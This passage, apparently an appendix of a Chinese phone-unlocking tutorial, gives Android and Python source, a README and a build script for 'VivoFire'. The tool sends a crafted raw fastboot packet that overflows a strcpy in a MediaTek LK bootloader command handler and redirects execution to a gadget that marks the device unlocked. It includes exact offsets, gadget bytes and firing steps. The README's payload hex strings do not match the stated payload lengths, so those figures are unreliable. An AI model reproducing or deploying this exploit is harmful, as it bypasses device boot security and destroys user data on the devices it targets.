                if (c != null) {
                    try {
                        if (c.moveToFirst()) {
                            int ni = c.getColumnIndex(OpenableColumns.DISPLAY_NAME);
                            if (ni >= 0 && !c.isNull(ni)) selectedName = c.getString(ni);
                            int si = c.getColumnIndex(OpenableColumns.SIZE);
                            if (si >= 0 && !c.isNull(si)) selectedSize = c.getLong(si);
                        }
                    } finally { c.close(); }
                }
            } catch (Throwable t) {
                appendLog("读取文件信息失败: " + t);
            }
            fileView.setText("已选择: " + (selectedName.isEmpty() ? uri.toString() : selectedName) + (selectedSize >= 0 ? "  (" + selectedSize + " bytes)" : ""));
            flashBtn.setEnabled(true);
            appendLog("已选择镜像: " + selectedName + " size=" + selectedSize);
        }
    }

    private int dp(int v) {
        return Math.round(getResources().getDisplayMetrics().density * v);
    }

    private static byte[] makeCtrl35() {
        byte[] out = new byte[PREFIX.length + 35];
        System.arraycopy(PREFIX, 0, out, 0, PREFIX.length);
        for (int i = PREFIX.length; i < out.length; i++) out[i] = (byte) 'A';
        return out;
    }

    private static byte[] makeFire() {
        byte[] out = new byte[PREFIX.length + 44 + GADGET.length + 3];
        System.arraycopy(PREFIX, 0, out, 0, PREFIX.length);
        int p = PREFIX.length;
        for (int i = 0; i < 44; i++) out[p++] = (byte) 'A';
        System.arraycopy(GADGET, 0, out, p, GADGET.length);
        p += GADGET.length;
        out[p++] = (byte) 'A';
        out[p++] = (byte) 'A';
        out[p++] = (byte) 'A';
        return out;
    }

    private UsbDevice findTarget() {
        if (usbManager == null) return null;
        Map<String, UsbDevice> list = usbManager.getDeviceList();
        if (list == null) return null;
        for (UsbDevice d : list.values()) {
            if (d.getVendorId() == VID && d.getProductId() == PID) return d;
        }
        return null;
    }

    private void refreshStatus() {
        StringBuilder sb = new StringBuilder();
        Map<String, UsbDevice> list = usbManager == null ? null : usbManager.getDeviceList();
        int n = list == null ? 0 : list.size();
        sb.append("USB 设备数: ").append(n).append("\n");
        if (list != null) {
            for (UsbDevice d : list.values()) {
                sb.append(String.format("  %04x:%04x  %s\n", d.getVendorId(), d.getProductId(), d.getDeviceName()));
            }
        }
        UsbDevice t = findTarget();
        if (t == null) {
            sb.append("未找到目标 fastboot 设备 0e8d:201c。\n请让目标进入 fastboot，用 OTG 线连接后点「刷新」。");
        } else {
            sb.append("找到目标 0e8d:201c，权限=").append(usbManager.hasPermission(t) ? "有" : "无").append("\n");
            UsbInterface intf = t.getInterfaceCount() > 0 ? t.getInterface(0) : null;
            if (intf != null) {
                sb.append("interface0: class=").append(intf.getInterfaceClass()).append(" subclass=").append(intf.getInterfaceSubclass())
                  .append(" protocol=").append(intf.getInterfaceProtocol()).append(" endpoints=").append(intf.getEndpointCount()).append("\n");
                for (int i = 0; i < intf.getEndpointCount(); i++) {
                    UsbEndpoint ep = intf.getEndpoint(i);
                    sb.append(String.format("  ep 0x%02x dir=%s type=%d max=%d\n", ep.getAddress(),
                            ep.getDirection() == UsbConstants.USB_DIR_OUT ? "OUT" : "IN",
                            ep.getType(), ep.getMaxPacketSize()));
                }
            }
        }
        statusView.setText(sb.toString());
    }

    private void setStatus(final String s) {
        runOnUiThread(new Runnable() { public void run() { statusView.setText(s); } });
    }

    private void appendLog(final String s) {
        runOnUiThread(new Runnable() { public void run() { logView.append(s + "\n"); } });
    }

    private void startSend(final String label, final byte[] payload) {
        if (busy) { appendLog("操作进行中，请等当前任务结束"); return; }
        UsbDevice d = findTarget();
        if (d == null) {
            setStatus("未发现 fastboot 设备 0e8d:201c。先让目标进入 fastboot 并连好 OTG。");
            return;
        }
        if (!usbManager.hasPermission(d)) {
            pendingPayload = payload;
            pendingLabel = label;
            pendingFlashUri = null;
            setStatus("请求 USB 权限，请在弹窗点「允许」…");
            requestUsbPermission(d);
            return;
        }
        doSend(d, label, payload);
    }

    private void requestUsbPermission(UsbDevice d) {
        Intent intent = new Intent(ACTION_USB_PERMISSION);
        intent.setPackage(getPackageName());
        int flags = PendingIntent.FLAG_UPDATE_CURRENT;
        if (Build.VERSION.SDK_INT >= 31) flags |= PendingIntent.FLAG_MUTABLE;
        PendingIntent pi = PendingIntent.getBroadcast(this, 0, intent, flags);
        usbManager.requestPermission(d, pi);
    }

    private void doSend(final UsbDevice dev, final String label, final byte[] payload) {
        busy = true;
        setStatus("发送 " + label + " (" + payload.length + "B)…");
        new Thread(new Runnable() {
            public void run() {
                final String result = transfer(dev, payload);
                busy = false;
                runOnUiThread(new Runnable() {
                    public void run() {
                        logView.append("==== [" + label + "] " + payload.length + "B ====\n" + result + "\n");
                        statusView.setText("完成 " + label + "，见日志。");
                    }
                });
            }
        }).start();
    }

    private String transfer(UsbDevice dev, byte[] payload) {
        StringBuilder out = new StringBuilder();
        UsbDeviceConnection conn = null;
        UsbInterface intf = null;
        try {
            if (dev.getInterfaceCount() < 1) return "设备没有接口\n";
            intf = dev.getInterface(0);
            if (intf == null) return "interface0 为 null\n";
            UsbEndpoint epOut = null, epIn = null;
            for (int i = 0; i < intf.getEndpointCount(); i++) {
                UsbEndpoint ep = intf.getEndpoint(i);
                if (ep.getType() != UsbConstants.USB_ENDPOINT_XFER_BULK) continue;
                if (ep.getDirection() == UsbConstants.USB_DIR_OUT && epOut == null) epOut = ep;
                if (ep.getDirection() == UsbConstants.USB_DIR_IN && epIn == null) epIn = ep;
            }
            out.append("interface0: out=").append(epOut == null ? "-" : String.format("0x%02x", epOut.getAddress()))
               .append(" in=").append(epIn == null ? "-" : String.format("0x%02x", epIn.getAddress())).append("\n");
            if (epOut == null) return out.append("没有 BULK OUT 端点\n").toString();
            conn = usbManager.openDevice(dev);
            if (conn == null) return out.append("openDevice 返回 null（权限/占用?）\n").toString();
            boolean claimed = conn.claimInterface(intf, true);
            out.append("claimInterface=").append(claimed).append("\n");
            if (!claimed) return out.append("claimInterface 失败\n").toString();
            int w = conn.bulkTransfer(epOut, payload, payload.length, 3000);
            out.append("OUT ").append(w).append(" / ").append(payload.length).append(" bytes\n");
            if (epIn != null && w >= 0) {
                byte[] buf = new byte[512];
                int r = conn.bulkTransfer(epIn, buf, buf.length, 3000);
                if (r > 0) {
                    byte[] resp = new byte[r];
                    System.arraycopy(buf, 0, resp, 0, r);
                    out.append("IN ").append(r).append("B: ").append(bytesToHex(resp)).append("\n");
                    out.append("ASCII: ").append(printable(resp)).append("\n");
                } else {
                    out.append("IN 读取: ").append(r).append("（超时或设备已复位；FIRE 后这属预期）\n");
                }
            }
        } catch (Throwable t) {
            out.append("异常: ").append(t.toString()).append("\n");
        } finally {
            if (conn != null) {
                try { if (intf != null) conn.releaseInterface(intf); } catch (Throwable ignored) {}
                try { conn.close(); } catch (Throwable ignored) {}
            }
        }
        return out.toString();
    }

    // ================= fastboot flash boot =================

    private void startFlashSelected() {
        if (busy) { appendLog("有任务进行中，请稍候"); return; }
        if (selectedUri == null) { setStatus("还没选镜像"); return; }
        UsbDevice d = findTarget();
        if (d == null) { setStatus("未发现 fastboot 设备 0e8d:201c。先让目标进 fastboot 并连好 OTG。"); return; }
        if (!usbManager.hasPermission(d)) {
            pendingFlashUri = selectedUri;
            pendingPayload = null;
            setStatus("请求 USB 权限，请在弹窗点「允许」…");
            requestUsbPermission(d);
            return;
        }
        confirmAndFlash(d, selectedUri);
    }

    private void confirmAndFlash(final UsbDevice d, final Uri uri) {
        final String name = selectedName == null || selectedName.isEmpty() ? uri.toString() : selectedName;
        new AlertDialog.Builder(this)
            .setTitle("确认刷入 boot")
            .setMessage("将把\n" + name + "\n写入目标机 boot 分区并重启。\n请确认这是刚用 Magisk 修补出的 magisk_patched 镜像。")
            .setPositiveButton("刷入", new DialogInterface.OnClickListener() {
                public void onClick(DialogInterface dialog, int which) { doFlash(d, uri, name); }
            })
            .setNegativeButton("取消", null)
            .show();
    }

    private void doFlash(final UsbDevice dev, final Uri uri, final String name) {
        busy = true;
        setStatus("开始刷入 " + name + "…");
        new Thread(new Runnable() {
            public void run() {
                final String result = flashBoot(dev, uri, name);
                busy = false;
                runOnUiThread(new Runnable() {
                    public void run() {
                        logView.append("==== [FLASH BOOT] " + name + " ====\n" + result + "\n");
                        statusView.setText("刷入流程结束，见日志。");
                    }
                });
            }
        }).start();
    }

    private String readResponse(UsbDeviceConnection conn, UsbEndpoint epIn, int totalTimeoutMs, boolean waitResult) {
        StringBuilder sb = new StringBuilder();
        byte[] buf = new byte[512];
        long deadline = System.currentTimeMillis() + totalTimeoutMs;
        while (System.currentTimeMillis() < deadline) {
            int r = conn.bulkTransfer(epIn, buf, buf.length, 2000);
            if (r > 0) {
                sb.append(new String(buf, 0, r, StandardCharsets.US_ASCII));
                String s = sb.toString();
                if (waitResult) {
                    if (s.contains("OKAY") || s.contains("FAIL")) break;
                } else {
                    break;
                }
            }
        }
        return sb.toString();
    }

    private String flashBoot(UsbDevice dev, Uri uri, String name) {
        StringBuilder out = new StringBuilder();
        UsbDeviceConnection conn = null;
        UsbInterface intf = null;
        InputStream in = null;
        try {
            ContentResolver cr = getContentResolver();
            long size = selectedSize;
            if (size <= 0) {
                Cursor c = cr.query(uri, null, null, null, null);
                if (c != null) {
                    try {
                        if (c.moveToFirst()) {
                            int si = c.getColumnIndex(OpenableColumns.SIZE);
                            if (si >= 0 && !c.isNull(si)) size = c.getLong(si);
                        }
                    } finally { c.close(); }
                }
            }
            if (size <= 0) return "无法获取镜像大小，停止\n";
            out.append("镜像: ").append(name).append("  size=").append(size).append(" (0x").append(Long.toHexString(size)).append(")\n");

            if (dev.getInterfaceCount() < 1) return out.append("设备没有接口\n").toString();
            intf = dev.getInterface(0);
            if (intf == null) return out.append("interface0 为 null\n").toString();
            UsbEndpoint epOut = null, epIn = null;
            for (int i = 0; i < intf.getEndpointCount(); i++) {
                UsbEndpoint ep = intf.getEndpoint(i);
                if (ep.getType() != UsbConstants.USB_ENDPOINT_XFER_BULK) continue;
                if (ep.getDirection() == UsbConstants.USB_DIR_OUT && epOut == null) epOut = ep;
                if (ep.getDirection() == UsbConstants.USB_DIR_IN && epIn == null) epIn = ep;
            }
            out.append("endpoints: out=").append(epOut == null ? "-" : String.format("0x%02x", epOut.getAddress()))
               .append(" in=").append(epIn == null ? "-" : String.format("0x%02x", epIn.getAddress())).append("\n");
            if (epOut == null || epIn == null) return out.append("缺少 BULK 端点\n").toString();

            conn = usbManager.openDevice(dev);
            if (conn == null) return out.append("openDevice 返回 null\n").toString();
            if (!conn.claimInterface(intf, true)) return out.append("claimInterface 失败\n").toString();

            String dl = String.format("download:%08x", size);
            int w = conn.bulkTransfer(epOut, dl.getBytes(StandardCharsets.US_ASCII), dl.length(), 3000);
            out.append("命令 '").append(dl).append("' -> OUT ").append(w).append("\n");
            if (w < 0) return out.append("发送 download 命令失败\n").toString();
            setStatus("等待设备 DATA 响应…");
            String resp = readResponse(conn, epIn, 6000, false);
            out.append("设备: ").append(resp.trim()).append("\n");
            if (!resp.startsWith("DATA")) return out.append("未收到 DATA 响应，停止\n").toString();

            in = cr.openInputStream(uri);
            if (in == null) return out.append("无法打开镜像文件\n").toString();
            byte[] buf = new byte[16384];
            long sent = 0;
            int lastDecile = -1;
            while (sent < size) {
                int want = (int) Math.min(buf.length, size - sent);
                int r = in.read(buf, 0, want);
                if (r < 0) break;
                byte[] chunk = new byte[r];
                System.arraycopy(buf, 0, chunk, 0, r);
                int off = 0;
                int fails = 0;
                while (off < r) {
                    byte[] part = chunk;
                    if (off > 0) {
                        part = new byte[r - off];
                        System.arraycopy(chunk, off, part, 0, part.length);
                    }
                    int n = conn.bulkTransfer(epOut, part, part.length, 5000);
                    if (n < 0) {
                        fails++;
                        if (fails > 5) return out.append("数据发送失败于 offset ").append(sent).append("\n").toString();
                        try { Thread.sleep(50); } catch (InterruptedException ignored) {}
                        continue;
                    }
                    fails = 0;
                    off += n;
                    sent += n;
                }
                int decile = (int) (sent * 10 / size);
                if (decile != lastDecile) {
                    lastDecile = decile;
                    out.append("已发送 ").append(sent).append(" / ").append(size).append(" (")
                       .append(sent * 100 / size).append("%)\n");
                    setStatus("正在发送镜像数据 " + (sent * 100 / size) + "%…");
                }
            }
            try { in.close(); } catch (Throwable ignored) {}
            in = null;
            out.append("镜像发送完成: ").append(sent).append(" / ").append(size).append(" bytes\n");
            if (sent != size) return out.append("发送长度不符，已停止（未执行 flash）\n").toString();

            setStatus("等待 download 的 OKAY…");
            resp = readResponse(conn, epIn, 30000, true);
            out.append("设备: ").append(resp.replace("\n", " | ").trim()).append("\n");
            if (!resp.contains("OKAY") || resp.contains("FAIL")) return out.append("download 未成功（未见 OKAY），停止\n").toString();

            String fl = "flash:boot";
            w = conn.bulkTransfer(epOut, fl.getBytes(StandardCharsets.US_ASCII), fl.length(), 3000);
            out.append("命令 '").append(fl).append("' -> OUT ").append(w).append("\n");
            if (w < 0) return out.append("发送 flash 命令失败\n").toString();
            setStatus("设备正在写入 boot 分区，等待 OKAY…");
            resp = readResponse(conn, epIn, 90000, true);
            out.append("设备: ").append(resp.replace("\n", " | ").trim()).append("\n");
            if (resp.contains("FAIL") || !resp.contains("OKAY")) return out.append("flash:boot 未确认成功，停止（不要重启，请把日志发我）\n").toString();

            String rb = "reboot";
            w = conn.bulkTransfer(epOut, rb.getBytes(StandardCharsets.US_ASCII), rb.length(), 3000);
            out.append("命令 'reboot' -> OUT ").append(w).append("\n");
            out.append("刷入完成！手机正在重启，请等 1-3 分钟进入系统。\n");
            setStatus("刷入完成，手机重启中。");
        } catch (Throwable t) {
            out.append("异常: ").append(t.toString()).append("\n");
        } finally {
            if (in != null) { try { in.close(); } catch (Throwable ignored) {} }
            if (conn != null) {
                try { if (intf != null) conn.releaseInterface(intf); } catch (Throwable ignored) {}
                try { conn.close(); } catch (Throwable ignored) {}
            }
        }
        return out.toString();
    }

    private static byte[] hexToBytes(String s) {
        String h = s.replaceAll("[^0-9a-fA-F]", "");
        if ((h.length() & 1) != 0) throw new IllegalArgumentException("hex 长度必须为偶数");
        byte[] out = new byte[h.length() / 2];
        for (int i = 0; i < out.length; i++) {
            out[i] = (byte) Integer.parseInt(h.substring(i * 2, i * 2 + 2), 16);
        }
        return out;
    }

    private static String bytesToHex(byte[] b) {
        StringBuilder sb = new StringBuilder(b.length * 2);
        for (byte x : b) sb.append(String.format("%02x", x & 0xff));
        return sb.toString();
    }

    private static String printable(byte[] b) {
        StringBuilder sb = new StringBuilder();
        for (byte x : b) {
            int c = x & 0xff;
            sb.append(c >= 32 && c < 127 ? (char) c : '.');
        }
        return sb.toString();
    }
}
```

### F.4 `README.md`（项目原始说明，v1/v2 背景）

```markdown
# VivoFire — PD2230K (V2230A) 13.0.23.18.W10 解锁裸包发送器

## 交付物
- `VivoFire.apk`（16.8 KB，包名 `com.dsh.vivofire`，minSdk 29 / target 35，已签名，无 root / 无危险权限）：
  在第二台**无 root** 手机上用 Android USB Host API 向目标 fastboot 设备发送 64 字节裸包。
- `fb_fire.py`：PC / rooted Termux 的 pyusb 版本（备用）。

APK 已在目标机上安装启动冒烟测试通过（界面正常、设备枚举正常），随后已卸载；目标机未做任何改动。

## 本次推导出的关键值（lk.img 构建戳 k6833v1_64_k419-526aecb1-20261111154944-20261112105532）
- 命令注册：`oem getinfo` @ 0x2c8cc，flags (1,0)，handler 表项 0x467624 → 0x4822ddad (file 0x2dfac)
- handler 0x2dfac；strcpy 0x3a820；调用点 0x2e112；dst = sp+0x18；src = 命令缓冲 + 13
- 缓冲到 saved LR 偏移 = 44 字节
- 锁状态：`0x71268`（thunk 0x246c4）设置 seccfg+0xc 并落盘；3 = unlocked
- gadget：0x71444 `movs r0,#3; bl 0x246c4` → VA 0x48271245 → LE `45 12 27 48`

## Payload
- Ctrl35 对照（48B）：hex = `6f656d20676574696e666f20201435`
- FIRE（64B）：hex = `6f656d20676574696e666f2020180445122748414141`

## 操作步骤（第二台手机，无 root）
1. 把 `VivoFire.apk` 传到第二台手机并安装（允许安装未知来源应用）。
2. 用 Type-C OTG 线/转接头把第二台手机（Host）连到目标机（V2230A）的 USB 口。
3. 让目标机进入 fastboot：
   - 可从本机当前无线 adb 执行 `adb reboot bootloader`（会让本机 DSH/无线 adb 全部断开，直到重启），
   - 或在第二台手机的 adb App 里执行 `adb reboot bootloader`。
4. 目标进 fastboot 后，在第二台手机打开 **VivoFire**，点「刷新」：
   应显示 `USB 设备数: 1`、`找到目标 0e8d:201c`、`interface0 ... out=0x01 in=0x81`。
   若没看到，重新插好 OTG / 确认目标确实在 fastboot（不是 Android 系统）。
5. 点 **「Ctrl35 对照(48B)」**，首次弹 USB 权限时点「允许」。
   - 期望：日志 `OUT 48 / 48 bytes`，并读到一段 IN 响应；设备**不断线、不重启**。
   - 若断线/重启 → 立即停止，不要点 FIRE（说明偏移有误）。
6. 确认对照通过后点 **「FIRE (64B)」**：
   - 期望：`OUT 64 / 64 bytes`，随后 USB 断线 / 设备复位（正常，写 seccfg 已在 gadget 的 `bl` 内完成）。
7. 目标会弹出「机器异常，将要恢复出厂设置」的恢复界面 → 按屏幕提示确认清除 `/data` 并重启。
8. 重启后验证（Android 内）：
   `ro.boot.verifiedbootstate=orange`、`ro.boot.flash.locked=0`、`ro.boot.vbmeta.device_state=unlocked`。
   再进 fastboot，用 App 点 `getvar:unlocked`（应回 yes）/ `getvar:secure`（应回 no）。

## 必须提前知道的后果
- **解锁会清空 /data 和 /sdcard**：本机 DSH 的工作区、下载、聊天记录（本会话）等全部会被清除。
  执行 FIRE 前请先把要保留的文件备份到外部设备/云。
- 只写 `seccfg`，不改 `lk`，理论风险低；但如果 64B 包被改坏/偏移错，最坏后果是当前 fastboot 会话崩溃重启。
- 不要用 fastboot CLI 发 FIRE：它的 8 字节 ASCII 长度头会占用 64 字节额度导致 payload 截断；APK 发的是裸包。
- 验证时 App 里的 `getvar:unlocked` / `getvar:secure` 是直接发送裸 ASCII 命令（无长度头），与 FIRE 同一传输层。
```

### F.5 `fb_fire.py`（PC/rooted Termux 的 pyusb 备用发送器，完整源码；同附录 C）

```python
#!/usr/bin/env python3
"""VivoFire payload sender for PD2230K 13.0.23.18.W10 (LK build 20261112105532).

Use on a PC or rooted Termux with pyusb, or use the VivoFire.apk on an unrooted
Android USB-host phone.

Payload facts (derived from the matching lk.img):
  - fastboot command buffer 64 bytes raw (usb_read 0x40, no length prefix)
  - command prefix registered: "oem getinfo" (11 bytes) + 2 spaces
  - handler 0x2dfac -> strcpy(0x3a820) into sp+0x18, saved LR at +44
  - gadget 0x71444: movs r0,#3; bl 0x246c4 (set lock state = 3 "unlocked")
  - Thumb VA 0x48271245 -> LE 45 12 27 48
"""
import sys

PREFIX = b"oem getinfo" + b"  "
GADGET = bytes([0x45, 0x12, 0x27, 0x48])

PAYLOADS = {
    "ctrl35": PREFIX + b"A" * 35,                        # 48 B lossless check
    "fire":   PREFIX + b"A" * 44 + GADGET + b"AAA",      # 64 B
    "getvar_unlocked": b"getvar:unlocked",               # verify (raw)
    "getvar_secure":   b"getvar:secure",
}

def raw_send(payload: bytes, timeout_ms: int = 3000) -> None:
    import usb.core, usb.util
    dev = usb.core.find(idVendor=0x0e8d, idProduct=0x201c)
    if dev is None:
        raise SystemExit("fastboot device 0e8d:201c not found")
    try:
        dev.set_configuration()
    except Exception:
        pass
    cfg = dev.get_active_configuration() if hasattr(dev, "get_active_configuration") else dev[0]
    intf = cfg[(0, 0)]
    usb.util.claim_interface(dev, intf)
    ep_out = next(e for e in intf if usb.util.endpoint_direction(e.bEndpointAddress) == usb.util.ENDPOINT_OUT)
    ep_in = next((e for e in intf if usb.util.endpoint_direction(e.bEndpointAddress) == usb.util.ENDPOINT_IN), None)
    n = dev.write(ep_out.bEndpointAddress, payload, timeout_ms)
    print("OUT", n, "/", len(payload))
    if ep_in is not None:
        try:
            resp = dev.read(ep_in.bEndpointAddress, 512, timeout_ms)
            b = bytes(resp)
            print("IN", len(b), b.hex())
            print("ASCII:", "".join(chr(c) if 32 <= c < 127 else "." for c in b))
        except Exception as e:
            print("IN read failed:", e)
    usb.util.release_interface(dev, intf)

if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "list"
    if mode == "list":
        for k, v in PAYLOADS.items():
            print(f"{k:16s} {len(v):2d}B  {v.hex()}")
    elif mode in PAYLOADS:
        p = PAYLOADS[mode]
        print(f"mode={mode} len={len(p)} hex={p.hex()}")
        if "--dry" not in sys.argv:
            raw_send(p)
    else:
        raise SystemExit("usage: fb_fire.py [ctrl35|fire|getvar_unlocked|getvar_secure|list] [--dry]")
```

### F.6 `build.sh`（VivoFire 2.0 参考构建脚本）

> 说明：如果只有本源码、没有我机器上的 `build/keystore.jks`，可按脚本注释里的 `keytool` 命令生成自己的签名密钥；若第二台手机已装旧版且签名不同，先卸载旧版再安装。`build/base.apk` 是从原项目留下的 manifest/resources 底包（若从零重建，用 `aapt2 link` 生成，见 §14 说明）。

```bash
#!/usr/bin/env bash
# VivoFire 2.0 构建脚本（适用于只改 Java、复用 base.apk 的场景）
set -euo pipefail

JAVA_HOME="${JAVA_HOME:-/usr/lib/jvm/java-21-openjdk-arm64}"
JAVA="$JAVA_HOME/bin/java"
JAVAC="$JAVA_HOME/bin/javac"

# 依赖文件（需自行准备）：
#   build/tools/android.jar     <- platform-35_r02.zip 的 android-35/android.jar
#   build/tools/d8.jar          <- build-tools_r35_linux.zip 的 android-15/lib/d8.jar
#   build/tools/apksigner.jar   <- build-tools_r35_linux.zip 的 android-15/lib/apksigner.jar
#   build/base.apk              <- aapt2 link 生成的 manifest/resources 底包
# 签名 keystore（若没有原 keystore，可用下方 keytool 生成自己的）：
#   keytool -genkeypair -keystore build/keystore.jks -alias vivofire \
#     -keyalg RSA -keysize 2048 -validity 10000 -storepass android -keypass android \
#     -dname "CN=VivoFire"

rm -rf build/obj2 build/dex2
mkdir -p build/obj2 build/dex2

"$JAVAC" -source 8 -target 8 -encoding UTF-8 \
  -classpath build/tools/android.jar \
  -d build/obj2 src/com/dsh/vivofire/MainActivity.java

"$JAVA" -cp build/tools/d8.jar com.android.tools.r8.D8 \
  --lib build/tools/android.jar --min-api 29 \
  --output build/dex2 $(find build/obj2 -name '*.class')

cp -f build/base.apk build/unsigned2.apk
(cd build/dex2 && zip -q -u ../unsigned2.apk classes.dex)

"$JAVA" -cp build/tools/apksigner.jar com.android.apksigner.ApkSignerTool sign \
  --ks build/keystore.jks --ks-pass pass:android --key-pass pass:android \
  --min-sdk-version 29 --out VivoFire-2.0.apk build/unsigned2.apk

"$JAVA" -cp build/tools/apksigner.jar com.android.apksigner.ApkSignerTool verify \
  --print-certs VivoFire-2.0.apk
```

### F.7 源码文件清单与说明

| 文件 | 作用 |
|---|---|
| `AndroidManifest.xml` | 声明包名 `com.dsh.vivofire`、`MainActivity`（MAIN/LAUNCHER）、`android.hardware.usb.host` 特性、minSdk 29/target 35 |
| `res/values/strings.xml` | App 名称 `VivoFire` |
| `src/com/dsh/vivofire/MainActivity.java` | 全部界面与逻辑（USB 枚举/权限、Ctrl35/FIRE payload、自定义 hex、SAF 选镜像、raw download/flash boot） |
| `fb_fire.py` | 无 Android 第二台手机时的 PC/Termux pyusb 备用发送器（仅解锁/getvar） |
| `build.sh` | 参考编译/签名脚本（需按注释准备 android.jar/d8.jar/apksigner.jar/base.apk） |
| `build/keystore.jks` | 原签名密钥（二进制，不能内嵌 MD；随源码 zip 提供，或用 keytool 自行生成） |
| `build/base.apk` | aapt2 link 生成的 manifest/resources 底包（无 dex，随源码 zip 提供） |

---

## 参考来源

- 原始酷安帖：https://www.coolapk.com/feed/75595405?s=Mzg5NjRiOGNjNzFhODZnNmIyNDJlMDN6a1612
- docs/ 下三篇解锁方法论文章（《LK栈溢出解锁_通用方法论》《PD2230_Root方案_Magisk》《PD2230_完整解锁方案》）均来源于该酷安帖；本教程在其基础上针对 13.0.23.18.W10 基线补全并完成实弹验证。
- 欢迎转载/引用，请注明来源链接。

## License

本项目采用 MIT + NO CLAUDE License（MITNC-1.0，SPDX-License-Identifier: LicenseRef-MITNC-1.0，2026-12-19），完整文本见 LICENSE 文件。
